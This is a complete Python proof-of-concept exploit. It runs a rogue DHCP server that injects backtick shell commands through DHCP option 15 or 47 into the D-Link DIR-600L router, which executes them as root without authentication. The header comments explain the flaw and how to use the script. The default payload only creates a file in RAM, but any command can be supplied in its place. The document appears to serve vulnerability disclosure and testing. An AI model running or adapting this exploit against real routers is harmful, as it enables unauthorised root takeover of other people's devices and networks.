#!/usr/bin/env python3
# Rogue DHCP server for the D-Link DIR-600L (rev B, firmware 2.17b02) WAN-side command injection.
#
# The router's WAN DHCP client callback (/var/servd/<WAN>-udhcpc.sh, generated at service start
# by /etc/services/INET/inet_ipv4.php) hands DHCP options to /usr/sbin/phpsh inside double
# quotes, and phpsh evaluates its own arguments with `echo $CMD | sh`. A backtick command in
# option 15 (domain name) or option 47 (NetBIOS scope) therefore runs as root the moment the
# lease is bound. No credentials are needed; the attacker only has to answer the WAN DHCP
# request.
#
# Usage: sudo python3 poc.py <interface> [option] [payload]
#   <interface>  a Layer-2 interface on the same segment as the router's WAN port
#   [option]     15 = domain name (default) or 47 = NetBIOS scope (both verified)
#   [payload]    shell text; the default creates an empty file in the router's RAM web root,
#                which can be checked from the LAN without logging in:
#                    curl -o /dev/null -w '%{http_code}\n' http://<router LAN IP>/docs/pwned.htm
#                -> 404 before, 200 after. The shell on the router is busybox ash 1.14.1, which
#                has no $(...) substitution: use backticks.
#
# Non-destructive: the default payload only creates /var/htdocs/web/pwned.htm (RAM, removed by
# a reboot). Start the PoC first, then reboot the router (or make its WAN DHCP client start a
# new transaction) and check the URL from the LAN side.
import socket
import struct
import sys

OPTION = 15                                   # DHCP option carrying the payload
PAYLOAD = b"x`touch /var/htdocs/web/pwned.htm`x"   # shell text delivered in that option
SERVER = "192.0.2.1"    # rogue DHCP server and default gateway (documentation range)
LEASE = "192.0.2.100"   # address offered to the router
MAGIC = b"\x63\x82\x53\x63"


def opt(code, data):
    return bytes([code, len(data)]) + data


def msg_type(req):
    """DHCP message type of a BOOTP packet (1 DISCOVER, 3 REQUEST ...), or None."""
    if len(req) < 240 or req[236:240] != MAGIC:
        return None
    i = 240
    while i + 1 < len(req):
        code, length = req[i], req[i + 1]
        if code == 255:
            break
        if code == 0:
            i += 1
            continue
        if code == 53 and length == 1:
            return req[i + 2]
        i += 2 + length
    return None


def build_reply(req, mtype, option=OPTION, payload=PAYLOAD):
    """DHCP OFFER (mtype 2) or ACK (mtype 5) answering the BOOTP request `req`.

    `option=None` leaves the injected option out (a plain lease, used as the control)."""
    r = bytearray(240)
    r[0:4] = bytes([2, 1, 6, 0])                 # BOOTREPLY, Ethernet, hardware address length 6
    r[4:8] = req[4:8]                            # transaction id
    r[10:12] = req[10:12]                        # flags (keeps the client's broadcast bit)
    r[16:20] = socket.inet_aton(LEASE)           # your (client) address
    r[20:24] = socket.inet_aton(SERVER)          # server address
    r[28:44] = req[28:44]                        # client hardware address
    r[236:240] = MAGIC
    o = bytearray()
    o += opt(53, bytes([mtype]))                 # DHCP message type
    o += opt(54, socket.inet_aton(SERVER))       # server identifier
    o += opt(51, struct.pack("!I", 3600))        # lease time
    o += opt(1, socket.inet_aton("255.255.255.0"))
    o += opt(3, socket.inet_aton(SERVER))        # router
    o += opt(6, socket.inet_aton(SERVER))        # DNS
    if option is not None:
        o += opt(option, payload)                # the injected option
    o += b"\xff"
    return bytes(r) + bytes(o)


def main():
    global OPTION, PAYLOAD
    iface = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    if len(sys.argv) > 2:
        OPTION = int(sys.argv[2])
    if len(sys.argv) > 3:
        PAYLOAD = sys.argv[3].encode()
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    try:
        s.setsockopt(socket.SOL_SOCKET, 25, iface.encode() + b"\x00")  # SO_BINDTODEVICE
    except OSError as e:
        print("[!] SO_BINDTODEVICE failed:", e)
    s.bind(("0.0.0.0", 67))
    print(f"[*] rogue DHCP on {iface}, option {OPTION}, payload={PAYLOAD!r}")
    while True:
        data, addr = s.recvfrom(2048)
        mt = msg_type(data)
        if mt == 1:
            s.sendto(build_reply(data, 2), ("255.255.255.255", 68))
            print("    -> OFFER")
        elif mt == 3:
            s.sendto(build_reply(data, 5), ("255.255.255.255", 68))
            print("    -> ACK")


if __name__ == "__main__":
    main()
